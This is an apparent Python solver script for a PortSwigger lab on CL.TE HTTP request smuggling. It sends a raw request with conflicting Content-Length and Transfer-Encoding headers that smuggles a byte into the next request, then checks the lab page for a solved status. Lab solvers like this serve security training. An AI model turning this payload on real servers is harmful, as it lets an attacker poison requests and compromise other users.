from __future__ import annotations

from psolver.http import RawHTTPSConnection


class BasicCLTESolver:
    def __init__(self, target: str):
        self.target = target

    def _host_header(self) -> bytes:
        from urllib.parse import urlparse

        parsed = urlparse(self.target)

        if not parsed.hostname:
            raise ValueError("Invalid target URL")

        return parsed.hostname.encode()

    def build_request_1(self) -> bytes:
        return (
            b"POST / HTTP/1.1\r\n"
            b"Host: " + self._host_header() + b"\r\n"
            b"Connection: keep-alive\r\n"
            b"Content-Type: application/x-www-form-urlencoded\r\n"
            b"Content-Length: 6\r\n"
            b"Transfer-Encoding: chunked\r\n"
            b"\r\n"
            b"0\r\n"
            b"\r\n"
            b"G"
        )

    def build_request_2(self) -> bytes:
        return (
            b"POST / HTTP/1.1\r\n"
            b"Host: " + self._host_header() + b"\r\n"
            b"Connection: close\r\n"
            b"Content-Length: 0\r\n"
            b"\r\n"
        )

    def run(self) -> bool:
        print(f"[*] Target: {self.target}")
        print("[*] Connecting...")

        with RawHTTPSConnection(self.target) as conn:
            print("[+] TLS connection established")

            request_1 = self.build_request_1()
            request_2 = self.build_request_2()

            print("\n--- Request #1 ---")
            print(request_1.decode("iso-8859-1"))
            print("--- End Request #1 ---\n")

            print("[*] Sending CL.TE request #1...")
            conn.send(request_1)

            print("[*] Sending POST request #2 on the same connection...")
            conn.send(request_2)

            print("[*] Both requests sent")

            print("[*] Receiving response...")
            response = conn.receive()

            print(f"[*] Received {len(response.raw)} bytes")

        text = response.text

        print("\n--- Response ---")
        print(text)
        print("--- End Response ---\n")

        # PortSwigger explicitly marks the lab as solved.
        if "widgetcontainer-lab-status is-solved" in text:
            print("[+] Lab solved!")
            return True

        print("[-] Success condition not detected")
        return False
